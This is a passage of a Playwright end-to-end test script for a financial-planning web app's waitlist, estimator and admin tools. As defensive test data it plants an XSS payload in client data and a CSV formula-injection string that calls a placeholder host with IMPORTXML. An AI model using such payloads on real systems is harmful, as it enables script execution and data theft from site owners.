        gd = await pg.evaluate("window.__mockDB().client_data.find(r => r.user_id.startsWith('ug')).data")
        assert gd["profile"]["state"] == "Texas" and "google" in json.dumps(gd.get("history", [])), gd.get("history")
        await pg.goto(B+"#settings"); await pg.wait_for_timeout(400)
        await pg.evaluate("() => { const S = window.__mockDB(); S.session = null; localStorage.setItem('MOCKDB', JSON.stringify(S)); }"); await pg.reload(); await pg.wait_for_timeout(600)
        # --- waitlist (#49): signed out, a bad email is refused, a good one is saved once, a second try still says thanks
        await pg.goto(B+"#waitlist"); await pg.wait_for_timeout(500)
        await pg.fill("#wle", "not-an-email"); await pg.check("#wlok"); await pg.click("#wlf button[type=submit]"); await pg.wait_for_timeout(300)
        assert await pg.locator("#wlf").count() == 1, "a bad email shouldn't be accepted"
        await pg.fill("#wle", "Future.Client@Example.com"); await pg.fill("#wln", "Pat"); await pg.click("#wlf button[type=submit]"); await pg.wait_for_timeout(500)
        assert "You're on the list" in await pg.inner_text("#wlbox"), "joining should say thanks"
        await pg.screenshot(path=os.path.join(HERE, "phone_waitlist.png"), full_page=True)
        await pg.evaluate("localStorage.removeItem('bl_waitlist')"); await pg.goto(B+"#home"); await pg.goto(B+"#waitlist"); await pg.wait_for_timeout(400)
        await pg.fill("#wle", "future.client@example.com"); await pg.check("#wlok"); await pg.click("#wlf button[type=submit]"); await pg.wait_for_timeout(500)
        assert "You're on the list" in await pg.inner_text("#wlbox"), "joining twice should still say thanks"
        assert await pg.evaluate("window.__mockDB().waitlist.length") == 1, "an email should only be on the list once"
        # --- crew plan interest list (#191): signed out, needs a team size, saves to the waitlist as kind "crew"
        # Money you might be missing (#283): the IRS's own example, and both sides of every income limit
        await pg.goto(B+"#missing"); await pg.wait_for_timeout(600)
        ms = await pg.evaluate("""() => { const S = (t, k, i) => saverMatch(t, k, i).usd, E = (t, k, i) => Math.round(eitcGuess(t, k, i).usd);
            return {irs: S(false, 0, 30000) / 2000 * 1500, full: [S(false, 0, 20500), S(false, 2, 30750), S(true, 0, 41000)], none: [S(false, 0, 35500), S(false, 1, 53250), S(true, 3, 71000), S(false, 0, 0)],
              last: [S(false, 0, 35499), S(false, 1, 53249), S(true, 3, 70999)], top: [E(false, 0, 8680), E(false, 1, 13020), E(true, 2, 18290), E(false, 3, 18290)],
              over: [[false, 0, 19540], [false, 1, 51593], [false, 2, 58629], [false, 3, 62974], [true, 0, 26820], [true, 1, 58863], [true, 2, 65899], [true, 3, 70244]].map(x => E(...x)), four: E(false, 4, 20000) === E(false, 3, 20000)}; }""")
        assert abs(ms["irs"] - 285) < .01 and ms["full"] == [1000] * 3 and ms["none"] == [0] * 4 and all(0 < x <= 20 for x in ms["last"]) and ms["top"] == [664, 4427, 7316, 8231] and ms["over"] == [0] * 8 and ms["four"], ms
        assert await pg.locator("#msout").is_hidden(), "no answer before all three questions"
        await pg.click('[data-ms="two"][data-v="0"]'); await pg.click('[data-ms="kids"][data-v="1"]'); await pg.fill("#msinc", "32,000"); mt = await pg.inner_text("#msout")
        assert "Up to $960 a year" in mt and "Earned Income Tax Credit" in mt and "Live in California?" in mt and "you'll get" not in mt.lower(), mt
        await pg.fill("#msinc", "45,000"); a = await pg.inner_text("#msout"); await pg.fill("#msinc", "45K"); assert await pg.inner_text("#msout") == a and "Saver's Match" in a, "45K is 45,000"
        # screen readers hear one short line after typing stops, not the whole card on every key
        assert await pg.get_attribute("#msout", "aria-live") is None and await pg.get_attribute("#mssay", "role") == "status"
        async def says(t):
            for _ in range(50):
                if t in await pg.evaluate("document.querySelector('#mssay').textContent"): return True
                await pg.wait_for_timeout(100)
        assert await says("Saver's Match")
        q = await pg.evaluate("() => { const i = document.querySelector('#msinc'), s = document.querySelector('#mssay'), was = s.textContent; i.value = '32,000'; i.dispatchEvent(new Event('input')); return [s.textContent === was, was.length]; }")
        assert q[0] and q[1] < 200 and await says("$960 a year from the Saver's Match"), q
        ew = await pg.evaluate("['2027-04-15', '2027-04-16'].map(d => missingFound(false, 1, 32000, d).html)")
        assert "in early 2027" in ew[0] and "in early 2027" not in ew[1] and "for three years after the April 2027 deadline" in ew[1], ew
        await pg.fill("#msinc", "150000"); mt = await pg.inner_text("#msout"); assert "Nothing here at that income" in mt and "Does your job match" in mt, mt
        await pg.fill("#msinc", "<b>x"); assert await pg.locator("#msout").is_hidden()
        assert "32" not in json.dumps(await pg.evaluate("Object.entries(localStorage).filter(([k, v]) => /32,?000/.test(v))")), "answers aren't saved"
        # the waitlist and crews pages are open sections too, and an empty tick box is a clear outline in dark mode
        th0 = await pg.evaluate("document.documentElement.dataset.theme"); await pg.evaluate("document.documentElement.dataset.theme = 'dark'")
        for page, box in (("waitlist", "#wlok"), ("crews", "#crok")):
            await pg.goto(B+"#"+page); await pg.wait_for_timeout(500)
            assert await pg.evaluate("document.querySelector('#view').matches('.openPage') && [...document.querySelectorAll('#view > .card')].every(c => getComputedStyle(c).borderLeftWidth === '0px')"), f"#{page} should use the open look"
            if not await pg.locator(box).count(): continue   # already on the list
            look = "q => { const e = document.querySelector(q), s = getComputedStyle(e); return [s.appearance, s.width, s.borderTopWidth, s.backgroundColor, getComputedStyle(e, '::before').visibility]; }"
            assert await pg.evaluate(look, box) == ["none", "24px", "2px", "rgba(0, 0, 0, 0)", "hidden"], await pg.evaluate(look, box)
            await pg.check(box); assert (await pg.evaluate(look, box))[3:] == ["rgb(240, 195, 107)", "visible"], await pg.evaluate(look, box); await pg.uncheck(box)
        await pg.evaluate("t => document.documentElement.dataset.theme = t", th0)
        await pg.goto(B+"#crews"); await pg.wait_for_timeout(500)
        t = await pg.inner_text("main"); assert "CalSavers" in t and "Nothing is offered yet" in t and "free" not in t.lower(), "the crews page should explain the rule without promises"
        await pg.fill("#cre", "Future.Client@Example.com"); await pg.check("#crok"); await pg.click("#crewf button[type=submit]"); await pg.wait_for_timeout(300)
        assert await pg.locator("#crewf").count() == 1, "a crew sign-up needs a team size"
        await pg.fill("#crb", "Pat's Detailing <b>"); await pg.fill("#crs", "4"); await pg.select_option("#crp", "none"); await pg.click("#crewf button[type=submit]"); await pg.wait_for_timeout(500)
        assert "on the list" in await pg.inner_text("#crewbox"), "joining the crew list should say thanks"
        assert await pg.evaluate("window.__mockDB().waitlist.length") == 2, "the same email can be on both lists once"
        assert await pg.evaluate("window.__mockDB().waitlist.some(w => w.kind === 'crew' && w.crew_size === 4 && w.has_plan === 'none')"), "crew details should be saved"
        await pg.screenshot(path=os.path.join(HERE, "phone_crews.png"), full_page=True)
        # --- a client's saved plan is their own data: a booby-trapped mix must not run code on the admin screen
        await pg.evaluate("""() => { const S = window.__mockDB(), j = S.profiles.find(p => p.email === 'jake@x.com'), r = S.client_data.find(x => x.user_id === j.id);
            const bad = '"><img src=x onerror="window.__pwned=1">'; r.data.plan.mix.stocks = bad; r.data.plan.mix['US stocks'] = bad; localStorage.MOCKDB = JSON.stringify(S); }""")
        # --- owner again: client detail, practice cash
        await pg.goto(B+"#signin"); await pg.click("#useEmail"); await pg.fill("#em","owner@example.com"); await pg.fill("#pw","correcthorse1"); await pg.click("#go"); await pg.wait_for_timeout(900)
        print("owner after sign-in at:", pg.url.split("#")[-1])
        if "code" in pg.url: await pg.fill("#c","123456"); await pg.click("button[type=submit]"); await pg.wait_for_timeout(1000)
        await pg.goto(B+"#admin/clients"); await pg.wait_for_timeout(1300); await pg.evaluate("document.querySelectorAll('details').forEach(d=>d.open=true)")
        assert await pg.locator('[data-pane="clients"]').is_visible(), "#admin/clients should open the Clients tab"
        assert await pg.locator('[data-cfk="active"]').count() == 1, "Clients should have filter chips"
        await pg.fill("#cq","jake"); await pg.wait_for_timeout(200)
        await pg.click("[data-cl]"); await pg.wait_for_timeout(400)
        print("DETAIL:", (await pg.inner_text("#cdetail"))[:420].replace("\n"," | "))
        assert not await pg.evaluate("window.__pwned"), "client data ran code on the admin screen"
        assert not await pg.locator("#clients img, #cdetail img").count(), "client data added HTML to the admin screen"
        print("ADMIN SAFE FROM CLIENT DATA: OK")
        # private staff notes: saved with who wrote them, and can't be changed afterwards
        await pg.fill("#cnt", "Called Jake: he asked about bonds. <b>not html</b>"); await pg.click("#cnadd"); await pg.wait_for_timeout(600)
        assert "Called Jake" in await pg.inner_text("#cnotes") and "owner@example.com" in await pg.inner_text("#cnotes"), "a note should show with who wrote it"
        assert not await pg.locator("#cnotes b").count(), "notes are plain text"
        assert "permission denied" in await pg.evaluate("(async () => { const {error} = await supabase.createClient().from('client_notes').update({note: 'x'}).eq('client', 'u1'); return error && error.message; })()"), "notes can't be edited"
        await at("tools")
        fb = await pg.inner_text("#betabox"); print("TESTER FEEDBACK:", fb[:240].replace("\n"," | "))
        assert "The chart labels were small" in fb and "4/5" in fb, "Admin should list tester feedback"
        assert not await pg.evaluate("window.__pwned2") and not await pg.locator("#betabox img").count(), "tester feedback ran code on the admin screen"
        assert "asked for a call" in await pg.inner_text("#needs") and "(555) 123-4567" in await pg.inner_text("#needs"), "Needs you should list the call request"
        wl = await pg.inner_text("#wla"); assert "future.client@example.com" in wl and "2 people" in wl and "Crew plan: Pat's Detailing <b>, 4 people, nothing yet" in wl, "Admin should list the waitlist, crews included"
        await pg.locator("#ovb").screenshot(path=os.path.join(HERE, "admin_feedback.png"))
        # CSV downloads that hold outside text keep a formula as text: a public waitlist name or a tester's answer that starts
        # like a formula could otherwise run when an owner opens the file in a spreadsheet
        await pg.evaluate("""() => { const S = window.__mockDB(); S.waitlist.push({id: 990, email: 'sneaky@example.com', name: '=IMPORTXML("https://x.example/?"&A2,"//a")', created_at: new Date().toISOString(), kind: 'person'});
            const r = S.client_data.find(x => x.data && x.data.beta && (x.data.beta.feedback || []).length); r.data.beta.feedback.unshift({at: new Date().toISOString(), answers: {confusing: '@SUM(1+1)'}});
            localStorage.MOCKDB = JSON.stringify(S); }""")
        await at("bots")
        for _ in range(2): await pg.click("#cmdall"); await pg.wait_for_timeout(400)
        await at("tools"); await pg.evaluate("document.querySelectorAll('#wla, #ovb').forEach(d => d.open = true)")
        async with pg.expect_download() as dl: await pg.click("#wlcsv")
        wcsv = open(await (await dl.value).path(), encoding="utf-8").read()
        assert '"\'=IMPORTXML(' in wcsv and '"future.client@example.com"' in wcsv, "a waitlist name that looks like a formula should stay text: " + wcsv[:300]
        async with pg.expect_download() as dl: await pg.click("#bcsv")
        bcsv = open(await (await dl.value).path(), encoding="utf-8").read()
        assert '"\'@SUM(1+1)"' in bcsv and "The chart labels were small" in bcsv, "a tester answer that looks like a formula should stay text: " + bcsv[:300]
        await pg.evaluate("""() => { const S = window.__mockDB(); S.waitlist = S.waitlist.filter(w => w.id !== 990);
            const r = S.client_data.find(x => x.data && x.data.beta && (x.data.beta.feedback || []).length); r.data.beta.feedback = r.data.beta.feedback.filter(f => !(f.answers && f.answers.confusing === '@SUM(1+1)'));
            localStorage.MOCKDB = JSON.stringify(S); }""")
        await at("bots")
        for _ in range(2): await pg.click("#cmdall"); await pg.wait_for_timeout(400)
        await at("tools")
        await at("clients")
        # legal and records: what they signed matches today's documents; a legal hold; their complete file
        await pg.wait_for_timeout(400); lg = await pg.inner_text("#clegal"); print("LEGAL:", lg[:200].replace("\n", " | "))
        assert "matches today's text" in lg and "2026-12-23" in lg, "Admin should show what the client signed and that it matches"
        pg.remove_listener("dialog", accept_dialog); pg.once("dialog", lambda d: asyncio.ensure_future(d.accept("Says he'll sue over a trade")))
        await pg.click("#hput"); await pg.wait_for_timeout(700); pg.on("dialog", accept_dialog)
        assert "On legal hold" in await pg.inner_text("#clegal"), "placing a hold should show on the client"
        async with pg.expect_download() as dl: await pg.click("#cfile")
        cf = json.load(open(await (await dl.value).path()))
        async with pg.expect_download() as report: await pg.click("#creport")
        html = open(await (await report.value).path(), encoding="utf-8").read()
        assert "jake@x.com" in html and "Recorded events" in html and "Hold placed" in html and "<script" not in html.lower()
        assert "Coverage" in html and "Source details" in html and 'href="#R001"' in html and 'id="R001"' in html
        assert (await report.value).suggested_filename.startswith("client-report-" + cf["person"]["id"] + "-")
        assert cf["person"]["email"] == "jake@x.com" and len(cf["signatures"]) >= 2 and cf["staff_notes"] and cf["legal_holds"], "the client file should hold everything about them"
        print("CLIENT FILE:", {k: (len(v) if isinstance(v, list) else type(v).__name__) for k, v in cf.items()})
        # account tools: sign-in info, lock with a reason, unlock; "see what they see" is read-only and saves nothing
        await pg.wait_for_timeout(300); ac = await pg.inner_text("#cacct"); assert "Signed in on" in ac and "iPhone" in ac, "account tools should show devices: " + ac[:200]
        pg.remove_listener("dialog", accept_dialog); pg.once("dialog", lambda d: asyncio.ensure_future(d.accept("Sign-ins from another country")))
        await pg.click('#cacct [data-act="lock"]'); await pg.wait_for_timeout(600); pg.on("dialog", accept_dialog)
        assert "Locked." in await pg.inner_text("#cacct"), "locking should show on the client"
        pg.remove_listener("dialog", accept_dialog); pg.once("dialog", lambda d: asyncio.ensure_future(d.accept("Confirmed it's him by phone")))
        await pg.click('#cacct [data-act="unlock"]'); await pg.wait_for_timeout(600); pg.on("dialog", accept_dialog)
        assert "Locked." not in await pg.inner_text("#cacct")
        mine_before = await pg.evaluate("JSON.stringify((window.__mockDB().client_data || []).find(r => r.user_id === window.__mockDB().session.uid) || null)")
        await pg.click("#vas"); await pg.wait_for_timeout(500)
        assert await pg.evaluate("!document.documentElement.dataset.founder"), "their screen should show in the colors they see"
        va = await pg.inner_text(".viewas"); assert "Viewing as" in va and "$" in va, "see what they see should show their Home: " + va[:200]
        assert await pg.evaluate("document.querySelector('.viewas-body').inert") is True, "the preview must not be clickable"
        assert await pg.locator(".viewas-bar").evaluate("""el => {
            const s = getComputedStyle(el);
            return s.color === 'rgb(50, 36, 7)' && s.backgroundColor === 'rgb(255, 223, 146)' && el.scrollWidth <= el.clientWidth + 1;
        }""")
        await pg.locator(".viewas").screenshot(path=os.path.join(HERE, "admin_view_as.png"))
        await pg.click("#vaclose"); await pg.wait_for_timeout(200); assert not await pg.locator(".viewas").count()
        await pg.click("#vas"); await pg.wait_for_selector("#vaclose"); await pg.evaluate("leavePage()"); assert not await pg.locator(".viewas").count(), "Back should close the preview too"
        assert mine_before == await pg.evaluate("JSON.stringify((window.__mockDB().client_data || []).find(r => r.user_id === window.__mockDB().session.uid) || null)"), "previewing must not save anything to the staff member's own data"
        acts = [x["action"] for x in await pg.evaluate("window.__mockDB().audit")]; assert "account lock" in acts and "viewed as client" in acts, "account actions should be in the audit log"
        det = await pg.inner_text("#cdetail"); print("PORTFOLIO:", det[det.find("Things to check"):][:700].replace("\n"," | "))
        assert "Things to check" in det and "Their portfolio" in det and "VTI" in det and "Bot health" in det
        await pg.evaluate("document.querySelectorAll('#cdetail details').forEach(d=>d.open=true)"); await pg.locator("#cdetail").screenshot(path=os.path.join(HERE, "admin_client.png"))
        await pg.click("#cgo"); await pg.wait_for_timeout(600)
        assert await pg.locator('[data-pane="bots"]').is_visible(), "Open in controls should switch to the Bots tab"
        await pg.fill("#cash","2500"); await pg.click('#ctl [data-a="add_cash"]'); await pg.wait_for_timeout(600)
        # switches are never mistaken for a repeat (#245): pause (answer lost), resume, pause again sends all three;
        # and a slow command never holds up the emergency stop
        sent = "(a) => window.__mockDB().commands.filter(c => c.action === a).length"
        n = await pg.evaluate(sent, "pause"); await pg.evaluate("window.__loseAnswer = 1")
        for line in ("pause", "resume", "pause"):
            await pg.fill("#cmd", line); await pg.press("#cmd", "Enter"); await pg.wait_for_timeout(500)
        assert await pg.evaluate(sent, "pause") == n + 2, "the second pause must reach the bots"
        n = await pg.evaluate("window.__mockDB().commands.filter(c => ['stop', 'unstop'].includes(c.action)).length")
        await pg.evaluate("window.__slow = 600"); await pg.fill("#cmd", "resume"); await pg.press("#cmd", "Enter"); await pg.wait_for_timeout(150)
        await pg.evaluate("document.querySelector('#kill').click()"); await pg.wait_for_timeout(150)
        assert await pg.evaluate("window.__mockDB().commands.filter(c => ['stop', 'unstop'].includes(c.action)).length") == n + 1, "the emergency stop must go out while another command is still on its way"
        await pg.wait_for_timeout(900); await pg.evaluate("window.__slow = 0")
        print("CMDS:", await pg.evaluate("window.__mockDB().commands.map(c=>c.portfolio_id+' '+c.action+' '+(c.value||'')).join(', ')"))
        print("ALERTS CARD:", (await pg.inner_text("#alerts"))[:200].replace("\n"," | "))
        await pg.screenshot(path=os.path.join(HERE, "admin2.png"), full_page=True)
        await pg.evaluate("""async () => { const S = window.__mockDB(), port = S.portfolios.find(x => x.id === 'client_x'); port.snapshot.plan.status = 'pending approval'; port.snapshot.plan.made = '2026-01-01T07:16:00'; localStorage.MOCKDB = JSON.stringify(S); }""")
        await pg.reload(); await pg.wait_for_timeout(1500)
        await at("today"); needs = await pg.inner_text("#needs")
        assert "waiting for their OK" in needs, "a client waiting on approval should show under Needs you"; print("NEEDS:", needs[:300].replace("\n"," | "))
        assert "Needs you" in needs
        # a Safety hold is one row with a readable time, and isn't counted again as an "exception" (#363)
        setplan = """(st) => { const S = window.__mockDB(), port = S.portfolios.find(x => x.id === 'client_x'); port.snapshot.plan.status = st;
          port.snapshot.plan.blocked = st === 'blocked' ? ['Buys would need more cash than the account has (no borrowing allowed).'] : []; localStorage.MOCKDB = JSON.stringify(S); }"""
        await pg.evaluate(setplan, "blocked"); await pg.reload(); await pg.wait_for_timeout(1500)
        await at("today"); needs = await pg.inner_text("#needs")
        others = await pg.evaluate("exceptionsList().filter(x => x[0] !== 'info' && !x[3] && !/^Safety hold: /.test(x[2])).length")
        assert needs.count("Safety hold") == 1 and "Safety hold (Jan 1, 7:16" in needs and "2026-01-01T07:16" not in needs, needs[:500]
        assert (f"{others} exception" in needs) if others else ("exception" not in needs), f"the hold shouldn't also count as an exception: {needs[:500]}"
        await pg.evaluate(setplan, "pending approval"); await pg.reload(); await pg.wait_for_timeout(1500); await at("today")
        await pg.locator("#needs").screenshot(path=os.path.join(HERE, "admin_needs.png"))
        if await pg.locator("#needs [data-go]").count():
            await pg.locator("#needs [data-go]").first.click(); await pg.wait_for_timeout(300)
            assert await pg.locator(".apane:not([hidden]) details[open]").count() or await pg.locator('[data-pane="today"]').is_visible(), "Go there should open the right box"
        await at("oversight")
        # --- oversight: review a day of trades, log and close a complaint, access review, export
        await pg.evaluate("document.querySelectorAll('details[id^=ov]').forEach(d=>d.open=true)")
        ovt = await pg.inner_text("#ovt"); print("TRADE REVIEW:", ovt[:200].replace("\n"," | "))
        if await pg.locator("#ovok").count():
            await pg.click("#ovok"); await pg.wait_for_timeout(700)
            assert "Reviewed by owner@example.com" in await pg.inner_text("#ovt"), "a reviewed day should say who reviewed it"
        await pg.fill("#cfrom","jake@x.com"); await pg.fill("#csum","Statement email went to junk."); await pg.click("#cadd"); await pg.wait_for_timeout(700)
        assert "Statement email went to junk." in await pg.inner_text("#ovc")
        pg.remove_listener("dialog", accept_dialog); pg.once("dialog", lambda d: asyncio.ensure_future(d.accept("Told him to mark it Not spam.")))
        await pg.click("[data-close]"); await pg.wait_for_timeout(700); pg.on("dialog", accept_dialog)
        assert "What we did: Told him" in await pg.inner_text("#ovc")
        assert "owner@example.com" in await pg.inner_text("#ova") and "on" in await pg.inner_text("#ova")
        async with pg.expect_download() as dl: await pg.click("#xgo")
        rec = json.load(open(await (await dl.value).path())); assert rec["clients"] and rec["complaints"] and "audit" in rec
        print("EXPORT:", {k: len(v) for k, v in rec.items() if isinstance(v, list)})
        await pg.evaluate("document.querySelectorAll('details').forEach(d => d.open = true)")
        await at("bots"); await pg.click("#apush"); await pg.wait_for_timeout(500)
        assert "_push_test" in await pg.evaluate("JSON.stringify(window.__mockDB().commands)"), "test notification button should ask the bot"
        await at("tools"); await pg.fill("#bt", "Up 5% today"); await pg.fill("#bb", "Nice"); await pg.click("#bsend"); await pg.wait_for_timeout(300)
        assert "_push_all" not in await pg.evaluate("JSON.stringify(window.__mockDB().commands)"), "money talk must be refused before sending"
        await pg.fill("#bt", "Everything's working again"); await pg.fill("#bb", "This morning's delay is fixed."); await pg.click("#bsend"); await pg.wait_for_timeout(500)
        assert "_push_all" in await pg.evaluate("JSON.stringify(window.__mockDB().commands)"), "message to all clients should go to the bot"
        await at("oversight")
        for sel in ("#ove", "#ovs", "#ovm", "#ovg", "#ovk"): assert "Loading" not in await pg.inner_text(sel), sel + " should load"
        # --- profits for every client, and every move one client's bot made, starting portfolio first
        await pg.evaluate("""() => { const S = window.__mockDB(), port = S.portfolios.find(x => x.id === 'client_x'), sn = port.snapshot;
            sn.deposits = 20000; sn.plan.equity = 21500; sn.start = {date: '2026-11-02', equity: 20000, cash: 20000, positions: {}};
            localStorage.MOCKDB = JSON.stringify(S); }""")
        await pg.reload(); await pg.wait_for_timeout(1500)
        await at("oversight"); await pg.evaluate("document.querySelector('#ovp').open = true")
        ovp = await pg.inner_text("#ovp"); assert "+$1,500 (+7.5%)" in ovp, "Profits should show worth-now minus put-in: " + ovp[:200]
        await pg.click("[data-hist]"); await pg.wait_for_timeout(1200)
        hist = await pg.inner_text("#chist"); print("HISTORY:", hist[:240].replace("\n", " | "))
        assert "Starting portfolio" in hist and "Started all in cash" in hist and "Every move" in hist and "Bought" in hist
        await pg.click('[data-hf="money"]'); await pg.wait_for_timeout(300)
        assert "Bought" not in await pg.inner_text("#chist"), "the Money filter should hide trades"
        assert await pg.locator('[data-pane="clients"]').is_visible(), "Every move from Profits should open the client on the Clients tab"
        await pg.locator("#cdetail").screenshot(path=os.path.join(HERE, "admin_every_move.png"))
        await pg.screenshot(path=os.path.join(HERE, "admin_oversight.png"), full_page=True)
        print("ERRORS:", errs)
        await b.close()
try:
    asyncio.run(main())
finally:
    SERVER.terminate()
